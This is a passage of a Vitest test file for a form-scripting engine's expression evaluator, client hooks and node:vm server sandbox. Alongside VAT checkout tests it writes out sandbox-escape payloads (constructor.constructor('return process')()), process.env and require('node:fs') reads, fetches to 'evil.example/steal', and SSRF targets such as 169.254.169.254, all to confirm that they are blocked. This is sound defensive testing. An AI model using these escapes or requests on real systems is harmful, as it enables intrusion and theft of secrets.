import { describe, expect, it } from 'vitest';
import {
  SHOWCASE_BLOCKS,
  SHOWCASE_CLIENT_SCRIPT,
  SHOWCASE_FORM_SLUG,
  SHOWCASE_SERVER_SCRIPT,
} from '@/db/seed';
import type { Block, FormMeta } from '@/lib/types';
import {
  computeDerivedValues,
  evaluateExpression,
  evaluateVisibility,
  interpolateText,
  runClientHook,
  runClientHookAsync,
} from '@/lib/engine';
import {
  runServerActionAsync,
  runServerScript,
  runServerScriptAsync,
} from '@/lib/engine/server-runner';

const SHOWCASE_META: FormMeta = {
  id: 'form-showcase-1',
  slug: SHOWCASE_FORM_SLUG,
  title: 'Event Ticket & VAT Checkout',
  description: 'Showcase form',
};

describe('expression engine', () => {
  describe('evaluateExpression', () => {
    it('evaluates basic arithmetic, comparisons, and nested value lookups', () => {
      const res = evaluateExpression(
        '(values.qty * values.price * 1.21).toFixed(2)',
        { qty: 3, price: 100 }
      );
      expect(res).toEqual({ ok: true, value: '363.00' });

      const empty = evaluateExpression('   ', { a: 1 });
      expect(empty).toEqual({ ok: true, value: undefined });
    });

    it('does not allow expressions to mutate caller values', () => {
      const original = { items: [1, 2], count: 2 };
      const res = evaluateExpression(
        '(values.items.push(3), values.items.length)',
        original
      );
      expect(res.ok).toBe(true);
      expect(res.value).toBe(3);
      expect(original.items).toEqual([1, 2]);
    });

    it('shadows forbidden globals as undefined', () => {
      const forbidden = [
        'window',
        'document',
        'globalThis',
        'self',
        'localStorage',
        'sessionStorage',
        'fetch',
        'XMLHttpRequest',
        'WebSocket',
        'Function',
        'eval',
        'process',
        'require',
        'module',
        'exports',
        'importScripts',
        'navigator',
        'location',
        'alert',
        'confirm',
        'prompt',
        'setTimeout',
        'setInterval',
        'top',
        'parent',
        'frames',
        'opener',
        'cookie',
      ];

      for (const name of forbidden) {
        const res = evaluateExpression(`typeof ${name}`, {});
        expect(res, `expected ${name} to be undefined`).toEqual({
          ok: true,
          value: 'undefined',
        });
      }

      const fetchCall = evaluateExpression('fetch("https://example.com")', {});
      expect(fetchCall.ok).toBe(false);
      expect(fetchCall.error).toBeTruthy();

      const processEnv = evaluateExpression('process.env', {});
      expect(processEnv.ok).toBe(false);
      expect(processEnv.error).toBeTruthy();
    });

    it('rejects dangerous sandbox escape patterns before execution', () => {
      const escapeAttempts = [
        '({}).constructor.constructor("return process")()',
        'values.__proto__',
        'Object.prototype',
        'values["constructor"]',
        "values['constructor']",
        'Reflect.get(values, "a")',
        'new Proxy({}, {})',
        'import("node:fs")',
      ];

      for (const expr of escapeAttempts) {
        const res = evaluateExpression(expr, { a: 1 });
        expect(res.ok, `expected "${expr}" to be blocked`).toBe(false);
        expect(res.value).toBeUndefined();
        expect(res.error).toMatch(/Blocked unsafe pattern/i);
      }
    });

    it('catches syntax and runtime errors cleanly without throwing', () => {
      const syntaxErr = evaluateExpression('values.a + *', { a: 1 });
      expect(syntaxErr.ok).toBe(false);
      expect(syntaxErr.error).toBeTruthy();

      const runtimeErr = evaluateExpression('values.missing.deepProp', {});
      expect(runtimeErr.ok).toBe(false);
      expect(runtimeErr.error).toBeTruthy();
    });
  });

  describe('evaluateVisibility', () => {
    it('returns visible: true for empty or undefined visibleIf', () => {
      expect(evaluateVisibility(undefined, {})).toEqual({ visible: true });
      expect(evaluateVisibility('', {})).toEqual({ visible: true });
      expect(evaluateVisibility('   ', {})).toEqual({ visible: true });
    });

    it('evaluates showcase VAT field visibility condition', () => {
      const vatBlock = SHOWCASE_BLOCKS.find((b) => b.key === 'vatNumber');
      expect(vatBlock?.visibleIf).toBe('values.needInvoice === true');

      expect(evaluateVisibility(vatBlock?.visibleIf, {})).toEqual({
        visible: false,
      });
      expect(
        evaluateVisibility(vatBlock?.visibleIf, { needInvoice: false })
      ).toEqual({ visible: false });
      expect(
        evaluateVisibility(vatBlock?.visibleIf, { needInvoice: true })
      ).toEqual({ visible: true });
    });

    it('returns visible: false with error on invalid visibility expressions', () => {
      const res = evaluateVisibility('values.nested.flag === true', {});
      expect(res.visible).toBe(false);
      expect(res.error).toBeTruthy();
    });
  });

  describe('interpolateText', () => {
    it('interpolates showcase paragraph and computed placeholder templates', () => {
      const introBlock = SHOWCASE_BLOCKS.find((b) => b.key === 'intro');
      const totalBlock = SHOWCASE_BLOCKS.find((b) => b.key === 'totalWithVat');

      const introResult = interpolateText(introBlock!.label, {
        attendees: [{ name: 'Ada' }, { name: 'Grace' }],
      });
      expect(introResult.errors).toEqual([]);
      expect(introResult.text).toBe(
        'Register attendees for ScriptForm Conf 2026. Currently registering 2 attendee(s) at €100 + 21% VAT each.'
      );

      const totalEmpty = interpolateText(totalBlock!.placeholder!, {});
      expect(totalEmpty).toEqual({ text: '€0.00', errors: [] });

      const totalFilled = interpolateText(totalBlock!.placeholder!, {
        totalWithVat: '242.00',
      });
      expect(totalFilled).toEqual({ text: '€242.00', errors: [] });
    });

    it('renders null and undefined as empty strings and records errors without throwing', () => {
      const nullish = interpolateText('Hello {{ values.missing }}!', {});
      expect(nullish).toEqual({ text: 'Hello !', errors: [] });

      const broken = interpolateText('Val: {{ values.a.b }} / {{ 1 + 1 }}', {});
      expect(broken.text).toBe('Val:  / 2');
      expect(broken.errors).toHaveLength(1);
    });
  });

  describe('computeDerivedValues', () => {
    it('computes showcase totalWithVat accurately and leaves caller state unmutated', () => {
      const inputValues = {
        attendees: [
          { name: 'Ada Lovelace', dietary: 'None' },
          { name: 'Alan Turing', dietary: 'Vegan' },
        ],
      };

      const derived = computeDerivedValues(SHOWCASE_BLOCKS, inputValues);
      expect(derived.errors).toEqual({});
      expect(derived.values.totalWithVat).toBe('242.00');
      expect(inputValues).not.toHaveProperty('totalWithVat');
    });

    it('evaluates chained computed blocks in order and captures per-field errors', () => {
      const blocks: Block[] = [
        {
          id: 'c1',
          key: 'subtotal',
          type: 'computed',
          label: 'Subtotal',
          expression: '(values.qty || 0) * 50',
        },
        {
          id: 'c2',
          key: 'total',
          type: 'computed',
          label: 'Total',
          expression: 'values.subtotal * 1.21',
        },
        {
          id: 'c3',
          key: 'broken',
          type: 'computed',
          label: 'Broken',
          expression: 'values.nonexistent.boom',
        },
      ];

      const res = computeDerivedValues(blocks, { qty: 2 });
      expect(res.values.subtotal).toBe(100);
      expect(res.values.total).toBe(121);
      expect(res.errors.broken).toBeTruthy();
      expect(Object.keys(res.errors)).toEqual(['broken']);
    });
  });
});

describe('client hook runner', () => {
  it('short-circuits cleanly on empty script', () => {
    const result = runClientHook('   ', 'onLoad', {
      values: { name: 'Ada' },
      errors: { name: null },
      optionsOverrides: { role: ['Admin'] },
    });

    expect(result).toEqual({
      values: { name: 'Ada' },
      errors: { name: null },
      optionsOverrides: { role: ['Admin'] },
      fieldOverrides: {},
      toasts: [],
      logs: [],
      durationMs: 0,
      blocked: false,
    });
  });

  it('supports onLoad, onChange, onBeforeSubmit, reactive form.values updates, setOptions, setError, and console capture', () => {
    const script = `
      const onLoad = (form) => {
        form.setValue('country', 'BE');
        if (form.values.country === 'BE') {
          form.setValue('currency', 'EUR');
        }
        form.setOptions('city', ['Brussels', { label: 'Antwerp', value: 'antwerp' }]);
        console.log('loaded', form.values.country);
      };

      let onChange = function(fieldKey, value, form) {
        console.warn('changed', fieldKey, value);
        if (fieldKey === 'coupon' && value === 'BAD') {
          form.setError('coupon', 'Invalid coupon');
        } else if (fieldKey === 'coupon') {
          form.setError('coupon', null);
        }
      };

      function onBeforeSubmit(form) {
        if (form.values.blockMe) {
          console.error('blocked explicitly');
          return false;
        }
        return true;
      }
    `;

    const loadRes = runClientHook(script, 'onLoad', { values: {} });
    expect(loadRes.error).toBeUndefined();
    expect(loadRes.blocked).toBe(false);
    expect(loadRes.values).toEqual({ country: 'BE', currency: 'EUR' });
    expect(loadRes.optionsOverrides.city).toEqual([
      'Brussels',
      { label: 'Antwerp', value: 'antwerp' },
    ]);
    expect(loadRes.logs).toHaveLength(1);
    expect(loadRes.logs[0]).toMatchObject({
      level: 'log',
      args: ['loaded', 'BE'],
      hook: 'onLoad',
    });
    expect(typeof loadRes.durationMs).toBe('number');
    expect(loadRes.durationMs).toBeGreaterThanOrEqual(0);

    const changeBad = runClientHook(script, 'onChange', {
      values: { coupon: 'BAD' },
      fieldKey: 'coupon',
      fieldValue: 'BAD',
    });
    expect(changeBad.errors.coupon).toBe('Invalid coupon');
    expect(changeBad.logs[0]).toMatchObject({
      level: 'warn',
      args: ['changed', 'coupon', 'BAD'],
      hook: 'onChange',
    });

    const blockedByReturnFalse = runClientHook(script, 'onBeforeSubmit', {
      values: { blockMe: true },
    });
    expect(blockedByReturnFalse.blocked).toBe(true);
    expect(blockedByReturnFalse.logs[0]).toMatchObject({
      level: 'error',
      args: ['blocked explicitly'],
      hook: 'onBeforeSubmit',
    });

    const blockedByExistingError = runClientHook(script, 'onBeforeSubmit', {
      values: { blockMe: false },
      errors: { coupon: 'Invalid coupon' },
    });
    expect(blockedByExistingError.blocked).toBe(true);

    const allowed = runClientHook(script, 'onBeforeSubmit', {
      values: { blockMe: false },
      errors: { coupon: null },
    });
    expect(allowed.blocked).toBe(false);
  });

  it('executes SHOWCASE_CLIENT_SCRIPT for initialization and EU VAT validation', () => {
    const loadRes = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onLoad', {
      values: {},
    });
    expect(loadRes.error).toBeUndefined();
    expect(loadRes.values.attendees).toEqual([{ name: '', dietary: 'None' }]);
    expect(loadRes.logs.some((l) => l.args.includes('[onLoad] Checkout initialized'))).toBe(true);

    // Invalid VAT sets error
    const invalidVat = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onChange', {
      values: { needInvoice: true, vatNumber: 'INVALID-VAT' },
      fieldKey: 'vatNumber',
      fieldValue: 'INVALID-VAT',
    });
    expect(invalidVat.errors.vatNumber).toMatch(/Invalid EU VAT format/i);

    // Valid VAT clears error
    const validVat = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onChange', {
      values: { needInvoice: true, vatNumber: 'BE0123456789' },
      errors: { vatNumber: 'Invalid EU VAT format (expected e.g. BE0123456789)' },
      fieldKey: 'vatNumber',
      fieldValue: 'BE0123456789',
    });
    expect(validVat.errors.vatNumber).toBeNull();

    // onBeforeSubmit blocks on missing attendee names
    const noNames = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onBeforeSubmit', {
      values: {
        attendees: [{ name: '   ', dietary: 'None' }],
        needInvoice: false,
      },
    });
    expect(noNames.blocked).toBe(true);
    expect(noNames.errors.attendees).toMatch(/at least one attendee/i);

    // onBeforeSubmit blocks on invalid VAT even with named attendee
    const badVatSubmit = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onBeforeSubmit', {
      values: {
        attendees: [{ name: 'Ada Lovelace', dietary: 'None' }],
        needInvoice: true,
        vatNumber: '123',
      },
    });
    expect(badVatSubmit.blocked).toBe(true);
    expect(badVatSubmit.errors.vatNumber).toMatch(/Invalid EU VAT format/i);

    // onBeforeSubmit passes with named attendee and valid VAT
    const validSubmit = runClientHook(SHOWCASE_CLIENT_SCRIPT, 'onBeforeSubmit', {
      values: {
        attendees: [{ name: 'Ada Lovelace', dietary: 'None' }],
        needInvoice: true,
        vatNumber: 'BE0123456789',
      },
    });
    expect(validSubmit.blocked).toBe(false);
    expect(validSubmit.errors.attendees).toBeNull();
    expect(validSubmit.errors.vatNumber).toBeNull();
  });

  it('blocks sandbox escapes and shadows forbidden globals in client hooks', () => {
    const inspectGlobals = `
      function onLoad(form) {
        form.setValue('types', {
          window: typeof window,
          document: typeof document,
          localStorage: typeof localStorage,
          fetch: typeof fetch,
          process: typeof process,
          require: typeof require,
          globalThis: typeof globalThis,
          eval: typeof eval,
          Function: typeof Function,
        });
      }
    `;
    const globalRes = runClientHook(inspectGlobals, 'onLoad', { values: {} });
    expect(globalRes.error).toBeUndefined();
    expect(globalRes.values.types).toEqual({
      window: 'undefined',
      document: 'undefined',
      localStorage: 'undefined',
      fetch: 'undefined',
      process: 'undefined',
      require: 'undefined',
      globalThis: 'undefined',
      eval: 'undefined',
      Function: 'undefined',
    });

    const escapeRes = runClientHook(
      `function onLoad(form) { return ({}).constructor.constructor('return process')(); }`,
      'onLoad',
      { values: {} }
    );
    expect(escapeRes.error).toMatch(/Blocked unsafe pattern/i);
    expect(escapeRes.logs.some((l) => l.level === 'error')).toBe(true);

    const fetchRes = runClientHook(
      `function onLoad() { fetch('https://evil.test'); }`,
      'onLoad',
      { values: {} }
    );
    expect(fetchRes.error).toBeTruthy();
    expect(fetchRes.logs.some((l) => l.level === 'error')).toBe(true);
  });

  it('catches syntax and runtime errors cleanly without throwing', () => {
    const syntaxRes = runClientHook('function onLoad( { broken', 'onLoad', {
      values: {},
    });
    expect(syntaxRes.error).toBeTruthy();
    expect(syntaxRes.logs.some((l) => l.level === 'error')).toBe(true);

    const runtimeRes = runClientHook(
      'function onChange() { throw new Error("boom in onChange"); }',
      'onChange',
      { values: {}, fieldKey: 'a', fieldValue: 1 }
    );
    expect(runtimeRes.error).toBe('boom in onChange');
    expect(runtimeRes.logs.some((l) => l.level === 'error')).toBe(true);
  });

  it('supports setHidden, setDisabled, setRequired, setLabel, setHint, setLoading, and toast', () => {
    const script = `
      function onChange(fieldKey, value, form) {
        form.setHidden('vatNumber', false);
        form.setDisabled('email', true);
        form.setRequired('vatNumber', true);
        form.setLabel('vatNumber', 'EU VAT ID');
        form.setHint('vatNumber', 'Format: BE0123456789');
        form.setLoading('vatNumber', true);
        form.toast('VAT field unlocked', 'success');
        form.toast('Default info toast');
      }
    `;

    const res = runClientHook(script, 'onChange', {
      values: { needInvoice: true },
      fieldOverrides: {
        vatNumber: { hidden: true },
      },
      fieldKey: 'needInvoice',
      fieldValue: true,
    });

    expect(res.error).toBeUndefined();
    expect(res.fieldOverrides.vatNumber).toEqual({
      hidden: false,
      required: true,
      label: 'EU VAT ID',
      hint: 'Format: BE0123456789',
      loading: true,
    });
    expect(res.fieldOverrides.email).toEqual({ disabled: true });
    expect(res.toasts).toHaveLength(2);
    expect(res.toasts[0]).toMatchObject({
      message: 'VAT field unlocked',
      tone: 'success',
    });
    expect(res.toasts[1]).toMatchObject({
      message: 'Default info toast',
      tone: 'info',
    });
  });

  it('supports async client hooks with sleep(), loading states, rejections, and timeout enforcement', async () => {
    const asyncScript = `
      async function onChange(fieldKey, value, form) {
        form.setLoading(fieldKey, true);
        await sleep(15);
        form.setValue('verified', true);
        form.setHint(fieldKey, 'Verified asynchronously');
        form.setLoading(fieldKey, false);
        form.toast('Done!', 'success');
        console.log('async done', fieldKey);
      }
    `;

    const okRes = await runClientHookAsync(asyncScript, 'onChange', {
      values: { vatNumber: 'BE0123456789' },
      fieldKey: 'vatNumber',
      fieldValue: 'BE0123456789',
    });
    expect(okRes.error).toBeUndefined();
    expect(okRes.values.verified).toBe(true);
    expect(okRes.fieldOverrides.vatNumber).toEqual({
      loading: false,
      hint: 'Verified asynchronously',
    });
    expect(okRes.toasts[0]).toMatchObject({ message: 'Done!', tone: 'success' });
    expect(okRes.logs[0]).toMatchObject({ level: 'log', args: ['async done', 'vatNumber'] });

    const rejectedRes = await runClientHookAsync(
      `async function onBeforeSubmit() { await sleep(5); throw new Error('async rejection'); }`,
      'onBeforeSubmit',
      { values: {} }
    );
    expect(rejectedRes.error).toBe('async rejection');
    expect(rejectedRes.blocked).toBe(true);

    const timedOutRes = await runClientHookAsync(
      `async function onLoad(form) { await sleep(500); form.setValue('tooLate', true); }`,
      'onLoad',
      { values: {} },
      { timeoutMs: 40 }
    );
    expect(timedOutRes.error).toMatch(/timed out/i);
    expect(timedOutRes.values.tooLate).toBeUndefined();
  });

  it('supports form.callAction with live onProgress flush, actionCalls logging, try/catch errors, and sync rejection', async () => {
    const progressSnapshots: Array<{
      loading?: boolean;
      hint?: string | null;
      city?: unknown;
    }> = [];

    const script = `
      async function onChange(fieldKey, value, form) {
        if (fieldKey !== 'postalCode') return;
        form.setLoading('postalCode', true);
        form.setHint('postalCode', 'Looking up...');
        try {
          const data = await form.callAction('lookupPostalCode', {
            postalCode: value,
            country: form.values.country || 'us',
          });
          form.setValue('city', data.city);
          form.setHint('postalCode', 'Matched ' + data.city);
        } catch (err) {
          form.setError('postalCode', err.message);
          form.setHint('postalCode', null);
        } finally {
          form.setLoading('postalCode', false);
        }
      }
    `;

    // 1. Successful callAction flushes onProgress while in flight
    const okRes = await runClientHookAsync(script, 'onChange', {
      values: { country: 'us', postalCode: '90210' },
      fieldKey: 'postalCode',
      fieldValue: '90210',
      onProgress: (partial) => {
        progressSnapshots.push({
          loading: partial.fieldOverrides.postalCode?.loading,
          hint: partial.fieldOverrides.postalCode?.hint,
          city: partial.values.city,
        });
      },
      callAction: async (name, params) => {
        expect(name).toBe('lookupPostalCode');
        expect(params).toEqual({ postalCode: '90210', country: 'us' });
        // onProgress should already have fired before awaiting callAction
        expect(progressSnapshots).toHaveLength(1);
        expect(progressSnapshots[0]).toEqual({
          loading: true,
          hint: 'Looking up...',
          city: undefined,
        });
        return {
          ok: true,
          data: { city: 'Beverly Hills', state: 'California' },
          durationMs: 12,
          outboundRequests: [
            {
              method: 'GET',
              url: 'https://api.zippopotam.us/us/90210',
              status: 200,
              ok: true,
              durationMs: 10,
            },
          ],
        };
      },
    });

    expect(okRes.error).toBeUndefined();
    expect(okRes.values.city).toBe('Beverly Hills');
    expect(okRes.fieldOverrides.postalCode).toEqual({
      loading: false,
      hint: 'Matched Beverly Hills',
    });
    expect(okRes.actionCalls).toHaveLength(1);
    expect(okRes.actionCalls?.[0]).toMatchObject({
      action: 'lookupPostalCode',
      ok: true,
      durationMs: 12,
    });
    expect(okRes.actionCalls?.[0]?.outboundRequests).toHaveLength(1);

    // 2. Failed action (!res.ok) throws inside hook so try/catch handles it cleanly
    const failedRes = await runClientHookAsync(script, 'onChange', {
      values: { country: 'us', postalCode: '00000' },
      fieldKey: 'postalCode',
      fieldValue: '00000',
      callAction: async () => ({
        ok: false,
        data: null,
        durationMs: 8,
        error: 'Postal code not found',
      }),
    });

    expect(failedRes.error).toBeUndefined();
    expect(failedRes.errors.postalCode).toBe('Postal code not found');
    expect(failedRes.fieldOverrides.postalCode?.loading).toBe(false);
    expect(failedRes.actionCalls).toHaveLength(1);
    expect(failedRes.actionCalls?.[0]).toMatchObject({
      action: 'lookupPostalCode',
      ok: false,
      error: 'Postal code not found',
    });

    // 3. Missing ctx.callAction rejects cleanly
    const unavailableRes = await runClientHookAsync(
      `async function onLoad(form) { await form.callAction('loadCountries'); }`,
      'onLoad',
      { values: {} }
    );
    expect(unavailableRes.error).toBe(
      'form.callAction() is unavailable in this environment'
    );

    // 4. Synchronous runClientHook rejects form.callAction
    const syncRes = runClientHook(
      `function onLoad(form) { form.callAction('loadCountries'); }`,
      'onLoad',
      { values: {} }
    );
    expect(syncRes.error).toContain('form.callAction() requires an async hook');
  });
});

describe('server script runner (node:vm)', () => {
  it('returns default output when script is empty', () => {
    const res = runServerScript('', {
      values: { name: 'Ada' },
      formMeta: SHOWCASE_META,
    });
    expect(res).toEqual({
      ok: true,
      output: { message: 'Thank you for your submission!' },
      logs: [],
      durationMs: 0,
    });
  });

  it('executes SHOWCASE_SERVER_SCRIPT deterministically with exact 21% VAT totals', () => {
    const input = {
      values: {
        contactName: 'Ada Lovelace',
        email: 'ada@example.com',
        attendees: [
          { name: 'Ada Lovelace', dietary: 'None' },
          { name: 'Grace Hopper', dietary: 'Vegetarian' },
          { name: 'Katherine Johnson', dietary: 'Vegan' },
        ],
        needInvoice: true,
        vatNumber: ' be0123456789 ',
      },
      formMeta: SHOWCASE_META,
    };

    const first = runServerScript(SHOWCASE_SERVER_SCRIPT, input);
    const second = runServerScript(SHOWCASE_SERVER_SCRIPT, input);

    expect(first.ok).toBe(true);
    expect(first.error).toBeUndefined();
    expect(first.output).toMatchObject({
      message: 'Registration confirmed!',
      attendeeCount: 3,
      subtotal: 300,
      vatAmount: 63,
      total: 363,
      vatIncluded: true,
      vatNumber: 'BE0123456789',
      event: 'Event Ticket & VAT Checkout',
    });
    expect(first.output?.referenceCode).toMatch(/^SF-[0-9A-F]{8}$/);
    expect(first.output?.referenceCode).toBe(second.output?.referenceCode);
    expect(first.logs).toHaveLength(1);
    expect(first.logs[0]).toMatchObject({
      level: 'log',
      hook: 'onSubmit',
    });
    expect(first.durationMs).toBeGreaterThanOrEqual(0);
  });

  it('isolates VM from process, process.env, require, fs, Buffer, global, globalThis, fetch, timers, and constructor escapes', () => {
    const probeScript = `
      function onSubmit() {
        return {
          process: typeof process,
          require: typeof require,
          fs: typeof fs,
          global: typeof global,
          globalThis: typeof globalThis,
          Buffer: typeof Buffer,
          fetch: typeof fetch,
          setTimeout: typeof setTimeout,
          setInterval: typeof setInterval,
          Function: typeof Function,
          eval: typeof eval,
        };
      }
    `;
    const probeRes = runServerScript(probeScript, {
      values: {},
      formMeta: SHOWCASE_META,
    });
    expect(probeRes.ok).toBe(true);
    expect(probeRes.output).toEqual({
      process: 'undefined',
      require: 'undefined',
      fs: 'undefined',
      global: 'undefined',
      globalThis: 'undefined',
      Buffer: 'undefined',
      fetch: 'undefined',
      setTimeout: 'undefined',
      setInterval: 'undefined',
      Function: 'undefined',
      eval: 'undefined',
    });

    const envAttempt = runServerScript(
      `function onSubmit() { return { secret: process.env.PATH }; }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(envAttempt.ok).toBe(false);
    expect(envAttempt.output).toBeNull();
    expect(envAttempt.error).toBeTruthy();

    const requireAttempt = runServerScript(
      `function onSubmit() { const fsMod = require('node:fs'); return { files: fsMod.readdirSync('.') }; }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(requireAttempt.ok).toBe(false);
    expect(requireAttempt.output).toBeNull();

    const escapeAttempt = runServerScript(
      `function onSubmit() { return this.constructor.constructor('return process')().env; }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(escapeAttempt.ok).toBe(false);
    expect(escapeAttempt.output).toBeNull();
    expect(escapeAttempt.error).toMatch(/Blocked unsafe pattern/i);
  });

  it('aborts infinite loops cleanly with a timeout error', () => {
    const res = runServerScript(
      `function onSubmit() { while (true) {} }`,
      { values: {}, formMeta: SHOWCASE_META },
      { timeoutMs: 100 }
    );
    expect(res.ok).toBe(false);
    expect(res.output).toBeNull();
    expect(res.error).toMatch(/timed out/i);
    expect(res.durationMs).toBeGreaterThanOrEqual(50);
  });

  it('handles syntax errors, runtime errors, missing onSubmit, and non-object return values cleanly', () => {
    const syntaxRes = runServerScript(
      `function onSubmit( { invalid`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(syntaxRes.ok).toBe(false);
    expect(syntaxRes.output).toBeNull();
    expect(syntaxRes.error).toBeTruthy();

    const runtimeRes = runServerScript(
      `function onSubmit() { throw new Error('server exploded'); }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(runtimeRes.ok).toBe(false);
    expect(runtimeRes.output).toBeNull();
    expect(runtimeRes.error).toBe('server exploded');

    const missingFn = runServerScript(
      `const x = 42;`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(missingFn.ok).toBe(false);
    expect(missingFn.error).toMatch(/onSubmit/i);

    const primitiveRes = runServerScript(
      `const onSubmit = () => 'confirmed-42';`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(primitiveRes.ok).toBe(true);
    expect(primitiveRes.output).toEqual({ result: 'confirmed-42' });

    const arrayRes = runServerScript(
      `function onSubmit() { return [1, 2, 3]; }`,
      { values: {}, formMeta: SHOWCASE_META }
    );
    expect(arrayRes.ok).toBe(true);
    expect(arrayRes.output).toEqual({ result: [1, 2, 3] });
  });

  it('runServerScriptAsync exposes frozen ctx.secrets and allowlisted ctx.fetch with outbound request logs', async () => {
    const calls: Array<{ url: string; method?: string; auth?: string }> = [];
    const mockFetch: typeof fetch = async (input, init) => {
      const url = typeof input === 'string' ? input : input.toString();
      const headers = (init?.headers ?? {}) as Record<string, string>;
      calls.push({ url, method: init?.method, auth: headers.Authorization });
      return new Response(JSON.stringify({ accepted: true, remoteId: 'rmt-42' }), {
        status: 201,
        statusText: 'Created',
        headers: { 'Content-Type': 'application/json' },
      });
    };

    const script = `
      async function onSubmit({ values, formMeta, ctx }) {
        let frozen = false;
        try {
          ctx.secrets.API_KEY = 'hacked';
        } catch {
          frozen = true;
        }
        const res = await ctx.fetch('https://hooks.acme.example/events', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            Authorization: 'Bearer ' + ctx.secrets.API_KEY,
          },
          body: JSON.stringify({ slug: formMeta.slug, email: values.email }),
        });
        const data = await res.json();
        return { frozen, status: res.status, ok: res.ok, remoteId: data.remoteId };
      }
    `;

    const res = await runServerScriptAsync(
      script,
      {
        values: { email: 'ada@scriptform.dev' },
        formMeta: SHOWCASE_META,
        scriptConfig: {
          allowedDomains: ['*.acme.example'],
          secrets: { API_KEY: 'secret-token-123' },
        },
      },
      { fetchImpl: mockFetch }
    );

    expect(res.ok).toBe(true);
    expect(res.output).toEqual({
      frozen: true,
      status: 201,
      ok: true,
      remoteId: 'rmt-42',
    });
    expect(calls).toEqual([
      {
        url: 'https://hooks.acme.example/events',
        method: 'POST',
        auth: 'Bearer secret-token-123',
      },
    ]);
    expect(res.outboundRequests).toHaveLength(1);
    expect(res.outboundRequests?.[0]).toMatchObject({
      method: 'POST',
      url: 'https://hooks.acme.example/events',
      status: 201,
      ok: true,
    });
  });

  it('runServerScriptAsync blocks non-allowlisted domains, private/loopback IPs, and enforces async timeout', async () => {
    const mockFetch: typeof fetch = async () =>
      new Response('{"ok":true}', { status: 200 });

    // Non-allowlisted domain
    const blockedDomain = await runServerScriptAsync(
      `async function onSubmit({ ctx }) { return await ctx.fetch('https://evil.example/steal'); }`,
      {
        values: {},
        formMeta: SHOWCASE_META,
        scriptConfig: { allowedDomains: ['api.good.example'], secrets: {} },
      },
      { fetchImpl: mockFetch }
    );
    expect(blockedDomain.ok).toBe(false);
    expect(blockedDomain.error).toMatch(/not in allowedDomains/i);
    expect(blockedDomain.outboundRequests).toHaveLength(1);
    expect(blockedDomain.outboundRequests?.[0]?.ok).toBe(false);

    // Private/loopback/metadata IPs blocked even with wildcard, unless explicitly listed
    const privateUrls = [
      'http://127.0.0.1:8080/admin',
      'http://10.0.0.5/internal',
      'http://169.254.169.254/latest/meta-data/',
      'http://192.168.1.10/router',
      'http://[::1]:3000/secret',
      'http://localhost:3000/api',
    ];
    for (const url of privateUrls) {
      const blockedIp = await runServerScriptAsync(
        `async function onSubmit({ ctx }) { return await ctx.fetch('${url}'); }`,
        {
          values: {},
          formMeta: SHOWCASE_META,
          scriptConfig: { allowedDomains: ['*.local', 'api.example.com'], secrets: {} },
        },
        { fetchImpl: mockFetch }
      );
      expect(blockedIp.ok, `expected ${url} to be blocked`).toBe(false);
      expect(blockedIp.error).toMatch(/private or loopback/i);
    }

    // Explicitly allowing localhost permits the fetch
    const explicitLocalhost = await runServerScriptAsync(
      `async function onSubmit({ ctx }) {
        const res = await ctx.fetch('http://localhost:3000/ping');
        return await res.json();
      }`,
      {
        values: {},
        formMeta: SHOWCASE_META,
        scriptConfig: { allowedDomains: ['localhost'], secrets: {} },
      },
      { fetchImpl: mockFetch }
    );
    expect(explicitLocalhost.ok).toBe(true);
    expect(explicitLocalhost.output).toEqual({ ok: true });

    // Async hanging promise times out cleanly
    const timedOut = await runServerScriptAsync(
      `async function onSubmit() { return await new Promise(() => {}); }`,
      { values: {}, formMeta: SHOWCASE_META },
      { timeoutMs: 50 }
    );
    expect(timedOut.ok).toBe(false);
    expect(timedOut.error).toMatch(/timed out/i);
  });

  it('runServerActionAsync executes named actions with ctx.fetch, frozen ctx.secrets, fallback action_<name>, and sandbox enforcement', async () => {
    const mockFetch: typeof fetch = async (input, init) => {
      const url = typeof input === 'string' ? input : input.toString();
      const headers = (init?.headers ?? {}) as Record<string, string>;
      if (url.includes('api.zippopotam.us/us/90210')) {
        return new Response(
          JSON.stringify({
            country: 'United States',
            'post code': '90210',
            places: [{ 'place name': 'Beverly Hills', state: 'California' }],
            authEcho: headers.Authorization || null,
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } }
        );
      }
      return new Response('Not Found', { status: 404 });
    };

    const script = `
      const actions = {
        async lookupPostalCode({ postalCode, country }, ctx) {
          let secretsFrozen = false;
          try {
            ctx.secrets.API_KEY = 'mutated';
          } catch {
            secretsFrozen = true;
          }
          const res = await ctx.fetch(
            'https://api.zippopotam.us/' + country + '/' + postalCode,
            { headers: { Authorization: 'Bearer ' + ctx.secrets.API_KEY } }
          );
          const json = await res.json();
          console.log('lookup ok for', ctx.formMeta.slug);
          return {
            city: json.places[0]['place name'],
            state: json.places[0].state,
            secretsFrozen,
            authEcho: json.authEcho,
            fromValues: ctx.values.country,
          };
        },
        listItems() {
          return ['alpha', 'beta'];
        },
      };

      async function action_ping(params) {
        return 'pong:' + (params.msg || '');
      }
    `;

    // 1. Primary actions[name] with ctx.fetch + ctx.secrets
    const lookupRes = await runServerActionAsync(
      script,
      {
        action: 'lookupPostalCode',
        params: { postalCode: '90210', country: 'us' },
        values: { country: 'us' },
        formMeta: SHOWCASE_META,
        scriptConfig: {
          allowedDomains: ['api.zippopotam.us'],
          secrets: { API_KEY: 'zip-secret' },
        },
      },
      { fetchImpl: mockFetch }
    );
    expect(lookupRes.ok).toBe(true);
    expect(lookupRes.action).toBe('lookupPostalCode');
    expect(lookupRes.data).toEqual({
      city: 'Beverly Hills',
      state: 'California',
      secretsFrozen: true,
      authEcho: 'Bearer zip-secret',
      fromValues: 'us',
    });
    expect(lookupRes.outboundRequests).toHaveLength(1);
    expect(lookupRes.outboundRequests[0]).toMatchObject({
      method: 'GET',
